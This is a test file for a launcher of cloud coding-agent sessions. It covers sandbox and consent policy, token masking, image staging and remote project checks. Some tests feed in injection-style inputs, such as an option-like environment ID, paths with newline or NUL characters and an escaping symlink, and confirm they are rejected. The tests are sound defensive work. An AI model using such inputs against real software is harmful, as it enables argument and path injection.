import { execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it, onTestFinished, vi } from "vitest";
import { hostConnectionKey } from "../../shared/session-keeper";
import { privateLaunchEnvironment } from "../../shared/agent-launch-environment";
import type { HostRecord, SessionRecord, StartSessionInput } from "../../shared/contracts";
import type { PaneHookState } from "../../shared/hook-contracts";
import type { RemoteCommandRunner } from "../remote";
import { ManualSessionStore } from "./ManualSessionStore";
import { DaemonBackend, type DaemonBackendClient } from "./DaemonBackend";
import * as agentOps from "../daemon/daemon-agent-ops";
import { freeSessionName, parseStartSessionInput, startNewSession, type NewSessionDependencies } from "./new-session";
import { CREATED_TERMINAL, SessionNameTakenError, type SessionBackend } from "./session-backend";
import * as sessionWorktree from "./session-worktree";
import type { NotedLaunch } from "../../daemon/protocol/daemon-protocol";
import { CustomAgentRegistry } from "../agent-catalog/CustomAgentRegistry";
import { probeSeatbeltAsync } from "../sandbox/SeatbeltSandbox";
import { probeBubblewrapAsync } from "../sandbox/BubblewrapSandbox";

vi.mock("../sandbox/SeatbeltSandbox", async (importOriginal) => ({
  ...await importOriginal<typeof import("../sandbox/SeatbeltSandbox")>(),
  probeSeatbeltAsync: vi.fn(async () => false),
}));
vi.mock("../sandbox/BubblewrapSandbox", async (importOriginal) => ({
  ...await importOriginal<typeof import("../sandbox/BubblewrapSandbox")>(),
  probeBubblewrapAsync: vi.fn(),
}));

const host = { id: "host-1", displayName: "host-a" } as HostRecord;

function pane(paneId: string, sessionName: string, currentCommand = "zsh"): PaneHookState {
  return { paneId, sessionName, windowIndex: 0, paneIndex: 0, active: true, windowActive: true, currentCommand, currentPath: "/", seq: 0 } as PaneHookState;
}

function fakes(options: {
  backend?: "tmux" | "moshi";
  listed?: string[];
  screens?: string[];
  typed?: "sent" | "busy";
  noTerminalFor?: number;
  /** What runs in front once the line is typed; "zsh" (with `afterScreen`) for an Agent the host lacks. */
  afterCommand?: string;
  afterScreen?: string;
  /** Names some other client makes between the list and the create. */
  raced?: string[];
} = {}) {
  const id = options.backend ?? "tmux";
  const screens = [...(options.screens ?? ["$ ", "$ "])];
  let missing = options.noTerminalFor ?? 0;
  let typedLine = false;
  const backend = {
    id,
    panes: vi.fn(async () => (missing-- > 0 ? [] : [pane(id === "tmux" ? "%7" : "d0123456789", created.at(-1)?.name ?? "", typedLine ? options.afterCommand ?? "claude" : "zsh")])),
    resolveTarget: vi.fn((panes: PaneHookState[], target: string) =>
      panes.find((candidate) => candidate.paneId === target) ?? panes.find((candidate) => candidate.sessionName === target)),
    capture: vi.fn(async () => (typedLine && options.afterScreen) || (screens.shift() ?? "$ ")),
    typeCommand: vi.fn<NonNullable<SessionBackend["typeCommand"]>>(async () => {
      typedLine = true;
      return options.typed ?? "sent";
    }),
    killSession: vi.fn(async () => undefined),
  };
  const raced = new Set(options.raced ?? []);
  const created: Array<{ hostId: string; name: string; cwd?: string }> = [];
  const records: SessionRecord[] = [];
  const commands: RemoteCommandRunner = { run: vi.fn(async () => ({ stdout: "MOSHI_WORKTREE\n/srv/example-repo\n/home/dev/.moshi/worktrees/example-repo-1a2b3c4d\nmoshi/1a2b3c4d\nabcdef1234567\nsrc/\n0\n", stderr: "", exitCode: 0 })) };
  const dependencies: NewSessionDependencies = {
    backends: {
      listAllSessions: vi.fn(async () => (options.listed ?? []).map((name) => ({ name, windows: 1, attachedClients: 0, backend: "tmux" as const }))),
      createSession: vi.fn(async (_host, input) => {
        if (raced.has(input.name) && input.exclusive) throw new SessionNameTakenError(input.name);
        created.push(input);
        return { name: input.name, windows: 1, attachedClients: 0, backend: id,
          ...(id === "moshi" ? { terminalId: "d0123456789" } : {}) };
      }),
      get: vi.fn(() => backend as never),
    },
    sessions: {
      create: vi.fn(async (_host, input) => {
        const record = { id: `manual:${input.name}`, provider: input.kind, hostId: input.hostId, remoteSessionId: input.tmuxTarget, displayName: input.name, ...(input.cwd ? { cwd: input.cwd } : {}), ...(input.agentType ? { agentType: input.agentType } : {}), tmuxPane: input.tmuxTarget, runtimeState: "ready" } as SessionRecord;
        records.push(record);
        return record;
      }),
    },
    commands,
    sleep: vi.fn(async () => undefined),
    worktreeId: () => "1a2b3c4d",
  };
  return { dependencies, backend, created, records, commands };
}

const start = (input: Partial<StartSessionInput>): StartSessionInput => parseStartSessionInput({ hostId: "host-1", agent: "claude", ...input });

const codexCloud = { agent: "codex", cloud: { provider: "codex", envId: "asenvcfg_42" } } as const;
const agyCloud = { agent: "antigravity", cloud: { provider: "agy", project: "my-project" } } as const;

function cloudFakes(options: Parameters<typeof fakes>[0] = {}) {
  const fixture = fakes(options);
  const { dependencies, backend } = fixture;
  let elapsed = 0;
  dependencies.now = () => elapsed;
  dependencies.sleep = async (ms) => { elapsed += ms; };
  dependencies.isLocal = () => true;
  dependencies.aiProxyEnv = () => ({});
  const sendText = vi.fn<SessionBackend["sendText"]>(async () => "sent");
  Object.assign(backend, { sendText });
  return { ...fixture, sendText };
}

describe("cloud session inputs", () => {
  it("rejects malformed and unknown cloud targets instead of dropping them", () => {
    for (const cloud of [false, 0, "", "codex", [], {}, { provider: "other" }, { provider: "unknown" },
      { provider: "codex", envId: "--bad" }, { provider: "codex", project: "other" },
      { provider: "agy", project: 1 }, { provider: "agy", envId: "other" }]) {
      expect(() => parseStartSessionInput({ hostId: host.id, agent: "codex", cloud })).toThrow(/cloud/iu);
    }
    expect(parseStartSessionInput({ hostId: host.id, agent: "codex", cloud: null })).not.toHaveProperty("cloud");
  });

  it("requires the matching agent, current checkout and no chat continuation", () => {
    expect(() => start({ ...codexCloud, agent: "shell" })).toThrow("requires agent codex");
    expect(() => start({ ...agyCloud, agent: "gemini" })).toThrow("requires agent antigravity");
    for (const target of [codexCloud, agyCloud]) {
      expect(() => start({ ...target, checkout: "worktree", directory: "/repo" })).toThrow("worktree");
      expect(() => start({ ...target, continueChatId: "chat-id" })).toThrow("continueChatId");
    }
  });

  it("retains normalized targets and up to 30 absolute Codex image paths", () => {
    const imagePaths = Array.from({ length: 30 }, (_, i) => `/staged/image-${i}.png`);
    expect(start({ agent: "codex", cloud: { provider: "codex", envId: " asenvcfg_42 " }, imagePaths }))
      .toEqual({ hostId: host.id, checkout: "current", ...codexCloud, imagePaths });
    expect(start({ agent: "antigravity", cloud: { provider: "agy", project: " my-project " } }))
      .toEqual({ hostId: host.id, checkout: "current", ...agyCloud });
    for (const invalid of [null, {}, "/img", [1], [null], [""], ["relative.png"], ["/a\0b"], ["/a\nb"],
      ["/a\u007fb"], ["/a\u0085b"], Array(1), [...imagePaths, "/one-more.jpg"]]) {
      expect(() => parseStartSessionInput({ hostId: host.id, ...codexCloud, imagePaths: invalid })).toThrow(/image/iu);
    }
    expect(() => start({ ...agyCloud, imagePaths })).toThrow("AGY Cloud does not support image attachments at launch");
    expect(() => start({ agent: "codex", imagePaths })).toThrow("requires a cloud session");
    expect(start({ imagePaths: [] })).not.toHaveProperty("imagePaths");
  });
});

describe("cloud session preflight", () => {
  const sandbox = { mode: "workspace-write", networkAccess: "none", autoApplyProjectContract: true } as const;
  const input = start({ ...codexCloud, directory: "/repo" });

  it("blocks remote hosts before reading any launch environment or making a session", async () => {
    const { dependencies, backend } = cloudFakes();
    dependencies.isLocal = () => false;
    dependencies.aiProxyEnv = vi.fn();
    for (const target of [codexCloud, agyCloud]) {
      await expect(startNewSession(dependencies, host, start(target))).rejects.toThrow("Cloud sessions can only be started from the local host");
    }
    expect(dependencies.aiProxyEnv).not.toHaveBeenCalled();
    expect(dependencies.backends.listAllSessions).not.toHaveBeenCalled();
    expect(backend.typeCommand).not.toHaveBeenCalled();
  });

  it("also refuses worktrees and AGY attachments from direct callers", async () => {
    const { dependencies, commands } = cloudFakes();
    await expect(startNewSession(dependencies, host, { ...input, checkout: "worktree" })).rejects.toThrow("worktree");
    await expect(startNewSession(dependencies, host, { ...start(agyCloud), imagePaths: ["/a.jpg"] })).rejects.toThrow("AGY Cloud");
    expect(commands.run).not.toHaveBeenCalled();
    expect(dependencies.backends.createSession).not.toHaveBeenCalled();
  });

  it("denies cloud execution by default under the OS sandbox and honors project denials", async () => {
    const { dependencies } = cloudFakes();
    dependencies.sandboxSettingsStore = { get: async () => sandbox };
    dependencies.resolveLaunchAccount = vi.fn();
    for (const policy of [undefined, { allowCloudExecution: false },
      { allowCloudExecution: true, projectOverrides: { "/repo/": false } }]) {
      dependencies.cloudPolicyStore = policy && { get: async () => policy };
      await expect(startNewSession(dependencies, host, input)).rejects.toThrow(/设置 › 沙箱.*allowCloudExecution.*Settings › Sandbox/u);
    }
    expect(dependencies.resolveLaunchAccount).not.toHaveBeenCalled();
    expect(dependencies.backends.createSession).not.toHaveBeenCalled();
  });

  it("allows explicit global or project consent without wrapping the cloud CLI in a local sandbox", async () => {
    for (const policy of [{ allowCloudExecution: true }, { allowCloudExecution: false, projectOverrides: { "/repo": true } }]) {
      const { dependencies, backend } = cloudFakes();
      dependencies.sandboxSettingsStore = { get: async () => sandbox };
      dependencies.cloudPolicyStore = { get: async () => policy };
      await expect(startNewSession(dependencies, host, input)).resolves.toMatchObject({ launch: "sent" });
      expect(backend.typeCommand.mock.calls[0][2]).toMatch(/^env .* codex --cloud --env asenvcfg_42$/u);
    }
  });

  it("does not read the cloud policy when the OS sandbox is off", async () => {
    const { dependencies } = cloudFakes();
    dependencies.sandboxSettingsStore = { get: async () => ({ ...sandbox, mode: "off" }) };
    dependencies.cloudPolicyStore = { get: vi.fn().mockRejectedValue(new Error("unreadable")) };
    await expect(startNewSession(dependencies, host, start(agyCloud))).resolves.toMatchObject({ launch: "sent" });
    expect(dependencies.cloudPolicyStore.get).not.toHaveBeenCalled();
  });

  it.each(["missing", "unavailable"] as const)("aborts on a %s Codex account without a fallback", async (status) => {
    const { dependencies } = cloudFakes();
    dependencies.accountEnv = vi.fn();
    dependencies.resolveLaunchAccount = async () => ({ status, accountId: "work", reason: "Cannot use selected account" });
    await expect(startNewSession(dependencies, host, input)).rejects.toThrow("Cannot use selected account");
    expect(dependencies.accountEnv).not.toHaveBeenCalled();
    expect(dependencies.backends.createSession).not.toHaveBeenCalled();
  });

  it.each(["accountEnv", "resolveLaunchAccount", "launchDefaults", "aiProxyEnv"] as const)(
    "propagates %s failures before creating a Codex session", async (key) => {
      const { dependencies } = cloudFakes();
      dependencies[key] = vi.fn().mockRejectedValue(new Error("launch configuration unavailable"));
      await expect(startNewSession(dependencies, host, input)).rejects.toThrow("launch configuration unavailable");
      expect(dependencies.backends.createSession).not.toHaveBeenCalled();
    },
  );
});

describe("unified cloud projects", () => {
  const project = {
    id: "cp_elo", name: "ELO", repo: "MisterRaindrop/ELO", codexEnvId: "asenvcfg_elo", agyProject: "elo-remote",
    createdAt: "2026-12-01T00:00:00Z", updatedAt: "2026-12-01T00:00:00Z",
  };
  const metadata = { projectId: project.id, projectName: project.name, repo: project.repo };
  const codex = start({ agent: "codex", cloud: { provider: "codex", projectId: project.id } });
  const agy = start({ agent: "antigravity", cloud: { provider: "agy", projectId: project.id }, prompt: "review this" });

  function useSessionStore(dependencies: NewSessionDependencies) {
    const dataDirectory = mkdtempSync(join(tmpdir(), "elo-cloud-session-"));
    onTestFinished(() => rmSync(dataDirectory, { recursive: true, force: true }));
    dependencies.sessions = new ManualSessionStore({ dataDirectory });
    return () => new ManualSessionStore({ dataDirectory }).list();
  }

  it("uses the project checkout for cloud policy and Codex, and persists the resolved environment", async () => {
    const { dependencies, backend, created } = cloudFakes({ afterCommand: "codex" });
    const reload = useSessionStore(dependencies);
    dependencies.cloudProjects = { get: vi.fn(async () => ({ ...project, localDirectory: "/repo" })) };
    dependencies.sandboxSettingsStore = { get: async () => ({
      mode: "workspace-write", networkAccess: "none", autoApplyProjectContract: true,
    }) };
    dependencies.cloudPolicyStore = { get: async () => ({ allowCloudExecution: false, projectOverrides: { "/repo": true } }) };
    const { session } = await startNewSession(dependencies, host, codex);
    expect(dependencies.cloudProjects.get).toHaveBeenCalledExactlyOnceWith(project.id);
    expect(created[0].cwd).toBe("/repo");
    expect(backend.typeCommand.mock.calls[0][2]).toContain("codex --cloud --env asenvcfg_elo");
    expect(session.cwd).toBe("/repo");
    expect(session.cloud).toEqual({ provider: "codex", envId: project.codexEnvId, ...metadata });
    await expect(reload()).resolves.toEqual([session]);
  });

  it.each([
    { raced: [], name: "ELO-codex" },
    { raced: ["ELO-codex"], name: "ELO-codex-2" },
  ])("generates $name from the project without using it as a directory", async ({ raced, name }) => {
    const { dependencies, created } = cloudFakes({ raced });
    dependencies.cloudProjects = { get: async () => project };
    await startNewSession(dependencies, host, codex);
    expect(created[0].name).toBe(name);
    expect(created[0]).not.toHaveProperty("cwd");
  });

  it("allows a manual Codex environment and session name but uses the saved project checkout", async () => {
    const { dependencies, created, backend } = cloudFakes();
    dependencies.cloudProjects = { get: async () => ({ ...project, localDirectory: "/repo" }) };
    await startNewSession(dependencies, host, {
      ...codex, cloud: { ...codexCloud.cloud, projectId: project.id }, directory: "/other", name: "review",
    });
    expect(created[0]).toMatchObject({ cwd: "/repo", name: "review" });
    expect(backend.typeCommand.mock.calls[0][2]).toContain("codex --cloud --env asenvcfg_42");
    expect(vi.mocked(dependencies.sessions.create).mock.calls[0][1].cloud).toEqual({ ...codexCloud.cloud, ...metadata });
  });

  it.each([
    { agyProject: project.agyProject, override: undefined, expected: "elo-remote" },
    { agyProject: undefined, override: undefined, expected: "ELO" },
    { agyProject: project.agyProject, override: "other", expected: "elo-remote" },
    { agyProject: undefined, override: "other", expected: "ELO" },
  ])("verifies AGY against $expected before sending the prompt and saves that project", async ({ agyProject, override, expected }) => {
    const { dependencies, backend, sendText } = cloudFakes({ afterCommand: "agy", afterScreen: `remote · ${expected}` });
    const reload = useSessionStore(dependencies);
    dependencies.cloudProjects = { get: async () => ({ ...project, agyProject }) };
    const { session, launchError } = await startNewSession(dependencies, host, {
      ...agy, directory: "/stale", cloud: { provider: "agy", projectId: project.id, project: override },
    });
    expect(launchError).toBeUndefined();
    expect(session.cwd).toBeUndefined();
    expect(backend.typeCommand.mock.calls[0][2]).toContain(`--project ${expected}`);
    expect(backend.typeCommand.mock.calls[0][2]).not.toContain(agy.prompt);
    expect(sendText).toHaveBeenCalledExactlyOnceWith(host, "%7", agy.prompt, 0);
    expect(session.cloud).toEqual({ provider: "agy", requestedProject: expected, ...metadata });
    await expect(reload()).resolves.toEqual([session]);
  });

  it("withholds the prompt when AGY shows the display name instead of the configured remote project", async () => {
    const { dependencies, sendText } = cloudFakes({ afterCommand: "agy", afterScreen: "remote · ELO" });
    dependencies.cloudProjects = { get: async () => project };
    const result = await startNewSession(dependencies, host, agy);
    expect(result.launchError).toContain(project.agyProject);
    expect(sendText).not.toHaveBeenCalled();
  });

  it("rejects an unknown ID before creating a session for either provider", async () => {
    const { dependencies } = cloudFakes();
    dependencies.cloudProjects = { get: async () => undefined };
    for (const input of [codex, agy]) {
      await expect(startNewSession(dependencies, host, input)).rejects.toThrow("找不到指定的云端项目 / Cloud project not found");
    }
    expect(dependencies.backends.createSession).not.toHaveBeenCalled();
    expect(dependencies.sessions.create).not.toHaveBeenCalled();
  });

  it("skips the store for a target without a project ID", async () => {
    const { dependencies } = cloudFakes();
    dependencies.cloudProjects = { get: vi.fn() };
    await startNewSession(dependencies, host, start(codexCloud));
    expect(dependencies.cloudProjects.get).not.toHaveBeenCalled();
    expect(vi.mocked(dependencies.sessions.create).mock.calls[0][1].cloud).toEqual(codexCloud.cloud);
  });

  it("retains the requested project ID when no store is configured", async () => {
    const { dependencies } = cloudFakes();
    await startNewSession(dependencies, host, codex);
    expect(vi.mocked(dependencies.sessions.create).mock.calls[0][1].cloud).toEqual(codex.cloud);
  });

  it("passes -C with a GitHub repo stub for Codex Cloud projects without codexEnvId, without polluting session.cwd", async () => {
    const { dependencies, backend } = cloudFakes({ afterCommand: "codex" });
    const reload = useSessionStore(dependencies);
    const ensureRepoStub = vi.fn(async (repo: string) => `/tmp/stubs/abcd1234/${repo.split("/")[1]}`);
    dependencies.cloudProjects = {
      get: async () => ({ id: "cp_openproxy", name: "openProxy", repo: "example/openProxy", createdAt: "", updatedAt: "" }),
      ensureRepoStub,
    };
    const { session } = await startNewSession(dependencies, host, start({
      agent: "codex",
      cloud: { provider: "codex", projectId: "cp_openproxy" },
      prompt: "what does this repo do?",
    }));
    expect(ensureRepoStub).toHaveBeenCalledExactlyOnceWith("example/openProxy");
    expect(backend.typeCommand.mock.calls[0][2]).toContain("codex --cloud -C /tmp/stubs/abcd1234/openProxy -- 'what does this repo do?'");
    expect(session.cwd).toBeUndefined();
    expect(session.cloud).toEqual({
      provider: "codex", projectId: "cp_openproxy", projectName: "openProxy", repo: "example/openProxy",
    });
    await expect(reload()).resolves.toEqual([session]);
  });

  it("skips the repo stub when Codex Cloud has an explicit codexEnvId", async () => {
    const { dependencies, backend } = cloudFakes({ afterCommand: "codex" });
    const ensureRepoStub = vi.fn(async () => "/tmp/stubs/unused");
    dependencies.cloudProjects = {
      get: async () => ({ ...project, codexEnvId: "asenvcfg_explicit", localDirectory: undefined }),
      ensureRepoStub,
    };
    await startNewSession(dependencies, host, codex);
    expect(ensureRepoStub).not.toHaveBeenCalled();
    expect(backend.typeCommand.mock.calls[0][2]).toContain("--env asenvcfg_explicit");
    expect(backend.typeCommand.mock.calls[0][2]).not.toContain(" -C ");
  });
});

describe("Codex Cloud launches", () => {
  it("uses staged images, private proxy and account values, and a non-resumable daemon recipe", async ({ onTestFinished }) => {
    const directory = mkdtempSync(join(tmpdir(), "elo-codex-images-"));
    onTestFinished(() => rmSync(directory, { recursive: true, force: true }));
    const file = join(directory, "image-ab-42.jpg");
    writeFileSync(file, Buffer.alloc(3 * 1024 * 1024)); // Exactly 4 MiB after base64.
    const { dependencies, backend } = cloudFakes({ backend: "moshi", afterCommand: "codex" });
    const savedEnv = { FOO: "private-value", MOSHI_PANE: "fake", CODEX_ACCESS_TOKEN: "saved-token" };
    dependencies.launchDefaults = async () => ({ agents: { codex: {
      commandOverride: "/opt/bin/codex", extraArgs: "--search --sandbox workspace-write", env: savedEnv,
    } } });
    dependencies.localImageDirectory = directory;
    dependencies.resolveLaunchAccount = vi.fn(async () => ({
      status: "managed" as const, accountId: "work", env: { CODEX_HOME: "/private/work" }, unset: ["OTHER_TOKEN"],
    }));
    dependencies.aiProxyEnv = async () => ({ HTTPS_PROXY: "http://private-proxy:9080" });
    const outcome = await startNewSession(dependencies, host, start({
      ...codexCloud, model: "gpt-test", permission: "full", effort: "high", imagePaths: [file], prompt: "review this",
    }));
    expect(outcome.launch).toBe("sent");
    expect(dependencies.resolveLaunchAccount).toHaveBeenCalledExactlyOnceWith("codex", host, { savedEnv });
    expect(dependencies.backends.createSession).toHaveBeenCalledWith(host, expect.objectContaining({
      launchEnv: { CODEX_HOME: "/private/work", HTTPS_PROXY: "http://private-proxy:9080", FOO: "private-value" },
    }));
    expect(dependencies.sessions.create).toHaveBeenCalledWith(host, expect.objectContaining({
      agentType: "codex", cloud: codexCloud.cloud, accountId: "work",
    }));
    expect(backend.typeCommand).toHaveBeenCalledTimes(1);
    const [, , command, recipe] = backend.typeCommand.mock.calls[0];
    expect(recipe).toEqual({
      agent: "codex", launchId: expect.stringMatching(/^[0-9a-f]{16}$/u), args: [], env: {},
      command: ["/usr/bin/false", "elo-cloud-session"],
    });
    expect(command).toContain(`env -u MOSHI_PANE -u MOSHI_DAEMON -u OTHER_TOKEN -u CODEX_ACCESS_TOKEN MOSHI_LAUNCH_ID=${recipe?.launchId}`);
    expect(command).toContain('CODEX_HOME="${MOSHI_AGENT_ENV_CODEX_HOME}"');
    expect(command).toContain('HTTPS_PROXY="${MOSHI_AGENT_ENV_HTTPS_PROXY}"');
    expect(command).toContain(`/opt/bin/codex --cloud --env asenvcfg_42 --model gpt-test -i ${realpathSync(file)} -- 'review this'`);
    expect(command).not.toMatch(/private-value|private-proxy|\/private\/work|saved-token/u);
    expect(command).not.toMatch(/--search|--sandbox|--dangerously|check_for_update_on_startup|--effort| -c /u);
  });

  it("rejects outside files, escaping symlinks, non-staged names and cumulative base64 overflow", async ({ onTestFinished }) => {
    const root = mkdtempSync(join(tmpdir(), "elo-codex-limit-"));
    onTestFinished(() => rmSync(root, { recursive: true, force: true }));
    const directory = mkdtempSync(join(root, "staged-"));
    const outside = join(root, "image-a.png");
    const link = join(directory, "image-b.png");
    const wrongName = join(directory, "notes.png");
    const large = join(directory, "image-c.jpg");
    const small = join(directory, "image-d.png");
    writeFileSync(outside, "x");
    writeFileSync(wrongName, "x");
    writeFileSync(large, Buffer.alloc(3 * 1024 * 1024));
    writeFileSync(small, "x");
    symlinkSync(outside, link);
    const { dependencies, backend } = cloudFakes();
    dependencies.localImageDirectory = directory;
    for (const file of [outside, link, wrongName]) {
      await expect(startNewSession(dependencies, host, start({ ...codexCloud, imagePaths: [file] }))).rejects.toThrow("staged ELO");
    }
    await expect(startNewSession(dependencies, host, start({ ...codexCloud, imagePaths: [large, small] })))
      .rejects.toThrow("4 MiB");
    expect(dependencies.backends.createSession).not.toHaveBeenCalled();
    expect(backend.typeCommand).not.toHaveBeenCalled();
  });

  it("records the system account but leaves a saved CODEX_HOME override unattributed", async () => {
    const system = cloudFakes();
    system.dependencies.resolveLaunchAccount = async () => ({ status: "system", accountId: "system", env: {}, unset: [] });
    await startNewSession(system.dependencies, host, start(codexCloud));
    expect(vi.mocked(system.dependencies.sessions.create).mock.calls[0][1].accountId).toBe("system");

    const { dependencies } = cloudFakes();
    const env = { CODEX_HOME: "/custom/profile" };
    dependencies.launchDefaults = async () => ({ agents: { codex: { env } } });
    dependencies.resolveLaunchAccount = async () => ({ status: "overridden", reason: "saved override", env: {}, unset: [] });
    dependencies.accountEnv = vi.fn();
    await startNewSession(dependencies, host, start(codexCloud));
    expect(dependencies.accountEnv).not.toHaveBeenCalled();
    expect(dependencies.backends.createSession).toHaveBeenCalledWith(host, expect.objectContaining({ launchEnv: env }));
    expect(vi.mocked(dependencies.sessions.create).mock.calls[0][1]).not.toHaveProperty("accountId");
  });

  it("masks the managed token for the legacy account environment without guessing an account ID", async () => {
    const { dependencies, backend } = cloudFakes();
    dependencies.accountEnv = vi.fn(async () => ({ CODEX_HOME: "/private/work" }));
    await startNewSession(dependencies, host, start(codexCloud));
    expect(dependencies.accountEnv).toHaveBeenCalledExactlyOnceWith("codex", host);
    expect(backend.typeCommand.mock.calls[0][2]).toContain("-u CODEX_ACCESS_TOKEN");
    expect(vi.mocked(dependencies.sessions.create).mock.calls[0][1]).not.toHaveProperty("accountId");
  });

  it("never retries a cloud command on a typing failure", async () => {
    const { dependencies, backend } = cloudFakes();
    backend.typeCommand.mockRejectedValueOnce(new Error("lost acknowledgement"));
    await expect(startNewSession(dependencies, host, start(codexCloud)))
      .resolves.toMatchObject({ launch: "failed", launchError: "lost acknowledgement" });
    expect(backend.typeCommand).toHaveBeenCalledTimes(1);
    expect(dependencies.backends.createSession).toHaveBeenCalledTimes(1);
  });
});

describe("daemon launch readiness", () => {
  const local = { ...host, username: "me", address: "127.0.0.1" };
  const terminal = {
    id: "d0123456789", name: "test", shellPromptReady: true, lastActivityAtMs: 1_000, observedAtMs: 20,
  };

  it("uses the daemon wall clock for the quiet interval even when the roster clock is stale", async () => {
    let daemonNowMs = 1_149;
    const client = { listTerminals: async () => [{ ...terminal, daemonNowMs }] } as unknown as DaemonBackendClient;
    const backend = new DaemonBackend(client, { localUser: "me" });
    onTestFinished(() => backend.dispose());
    await expect(backend.shellPromptReady(local, terminal.id)).resolves.toBe("waiting");
    daemonNowMs++;
    await expect(backend.shellPromptReady(local, terminal.id)).resolves.toBe("ready");
  });

  it("bypasses an outstanding probe and cached foreground and forgets pre-launch probes on send", async () => {
    let resolveShell!: (info: { foreground: string }) => void;
    const stale = new Promise((resolve) => { resolveShell = resolve; });
    const request = vi.fn().mockReturnValueOnce(stale).mockResolvedValueOnce({ foreground: "zsh" })
      .mockResolvedValueOnce({ foreground: "zsh" }).mockResolvedValue({ foreground: "agy" });
    const client = { request, listTerminals: async () => [terminal] } as unknown as DaemonBackendClient;
    const backend = new DaemonBackend(client, { localUser: "me" });
    const typeCommand = vi.spyOn(agentOps, "typeCommand").mockResolvedValue("sent");
    onTestFinished(() => { typeCommand.mockRestore(); backend.dispose(); });
    const old = backend.getForegroundCommand(terminal.id, { host: local });
    await expect(backend.getForegroundCommand(terminal.id, { fresh: true })).resolves.toBe("zsh");
    await backend.typeCommand(local, terminal.id, "agy");
    await expect(backend.getForegroundCommand(terminal.id, { host: local })).resolves.toBe("zsh");
    resolveShell({ foreground: "pre-launch" });
    await old;
    await expect(backend.getForegroundCommand(terminal.id, { host: local })).resolves.toBe("zsh");
    await expect(backend.getForegroundCommand(terminal.id, { fresh: true })).resolves.toBe("agy");
    expect(request).toHaveBeenCalledTimes(4);
    expect(request).toHaveBeenLastCalledWith("processInfo", { id: terminal.id });
  });
});

describe("AGY Cloud project verification", () => {
  const prompt = "review the private change";
  const input = start({ ...agyCloud, prompt, permission: "full", model: "gemini-test", effort: "high" });
  const ready = "Type your message\nremote · my-project";
  const initializing = "Initializing…\nremote · my-project";
  const signingIn = "Signing in...\nremote · my-project";
  const unverified = {
    launch: "sent",
    launchError: "未能确认 AGY 云端已进入目标项目「my-project」（可能发生回退或仍在等待确认），第一条消息未自动发出，请确认终端状态栏项目后手动发送。",
  };

  it("waits past 15 seconds of optimistic project labels and sends once after the remote project settles", async () => {
    const screens = ["$", "$", signingIn, signingIn, ...Array<string>(100).fill(initializing), ready, ready];
    const { dependencies, backend, sendText } = cloudFakes({ afterCommand: "agy", screens });
    dependencies.accountEnv = vi.fn();
    dependencies.resolveLaunchAccount = vi.fn();
    dependencies.aiProxyEnv = () => ({ HTTPS_PROXY: "http://private-proxy:9080" });
    dependencies.launchDefaults = async () => ({ agents: { antigravity: {
      commandOverride: "/opt/agy", extraArgs: "--mode auto --sandbox", env: { AGY_ADC_AUTH: "1", FOO: "private-value" },
    } } });
    const result = await startNewSession(dependencies, host, input);
    expect(result.launch).toBe("sent");
    expect(result.launchError).toBeUndefined();
    expect(dependencies.resolveLaunchAccount).not.toHaveBeenCalled();
    expect(dependencies.accountEnv).not.toHaveBeenCalled();
    expect(dependencies.backends.createSession).toHaveBeenCalledWith(host, expect.objectContaining({
      launchEnv: { AGY_CLI_DISABLE_AUTO_UPDATE: "true", HTTPS_PROXY: "http://private-proxy:9080", FOO: "private-value" },
    }));
    const record = vi.mocked(dependencies.sessions.create).mock.calls[0][1];
    expect(record.agentType).toBe("antigravity");
    expect(record.cloud).toEqual({ provider: "agy", requestedProject: "my-project" });
    expect(record).not.toHaveProperty("accountId");
    const recipe = backend.typeCommand.mock.calls[0][3];
    expect(recipe).toEqual({
      agent: "antigravity", launchId: expect.stringMatching(/^[0-9a-f]{16}$/u), args: [], env: {},
      command: ["/usr/bin/false", "elo-cloud-session"],
    });
    expect(backend.typeCommand).toHaveBeenCalledExactlyOnceWith(host, "%7",
      `env -u MOSHI_PANE -u MOSHI_DAEMON -u AGY_ADC_AUTH MOSHI_LAUNCH_ID=${recipe?.launchId} AGY_CLI_DISABLE_AUTO_UPDATE=true ` +
      'HTTPS_PROXY="${MOSHI_AGENT_ENV_HTTPS_PROXY}" FOO="${MOSHI_AGENT_ENV_FOO}" ' +
      `/opt/agy --remote-agent --settings '{"modelProvider":""}' --project my-project --model gemini-test --effort high`, recipe);
    expect(dependencies.now?.()).toBeGreaterThan(15_000);
    expect(backend.capture).toHaveBeenCalledTimes(screens.length);
    expect(sendText).toHaveBeenCalledExactlyOnceWith(host, "%7", prompt, 0);
  });

  it.each([
    "remote · CLI Project (MacBook-Pro.local)",
    "Project Not Found\nremote · my-project",
    "remote · my-project-backup",
    "remote · my-project backup",
    "remote · My-project",
    "remote · my-project\nremote · CLI Project (MacBook-Pro.local)",
    "remote · my-project · remote · CLI Project (MacBook-Pro.local)",
    "Do you trust the contents of this project?\nremote · my-project",
    "remote · my-project\nChoose a theme\nEnter to confirm · Esc to cancel",
  ])("withholds the prompt if startup leads to %s", async (screen) => {
    const { dependencies, backend, sendText } = cloudFakes({
      afterCommand: "agy", screens: ["$", "$", initializing, initializing, screen, screen, ready, ready],
    });
    await expect(startNewSession(dependencies, host, input)).resolves.toMatchObject(unverified);
    expect(backend.typeCommand).toHaveBeenCalledTimes(1);
    expect(backend.typeCommand.mock.calls[0][2]).not.toContain(prompt);
    expect(sendText).not.toHaveBeenCalled();
  });

  it("remembers a transient project warning before the keeper sees AGY take over the shell", async () => {
    const { dependencies, backend, sendText } = cloudFakes({
      afterCommand: "agy", screens: ["$", "$", "Project Not Found", ready, ready],
    });
    const shell = pane("%7", "moshi-antigravity");
    backend.panes.mockResolvedValueOnce([shell]).mockResolvedValueOnce([shell]);
    await expect(startNewSession(dependencies, host, input)).resolves.toMatchObject(unverified);
    expect(sendText).not.toHaveBeenCalled();
  });

  it("does not paste into a shell even when the last remote status is still visible", async () => {
    const { dependencies, sendText } = cloudFakes({ afterCommand: "zsh", afterScreen: ready });
    await expect(startNewSession(dependencies, host, input)).resolves.toMatchObject(unverified);
    expect(sendText).not.toHaveBeenCalled();
  });

  it("waits for fresh foreground evidence when the cached pane still reports zsh", async () => {
    const { dependencies, backend, sendText } = cloudFakes({ backend: "moshi", afterCommand: "zsh", afterScreen: ready });
    const getForegroundCommand = vi.fn<NonNullable<SessionBackend["getForegroundCommand"]>>(async (_id, options) =>
      options?.fresh && dependencies.now!() >= 2_000 ? "agy" : "zsh");
    Object.assign(backend, { getForegroundCommand });
    const result = await startNewSession(dependencies, host, input);
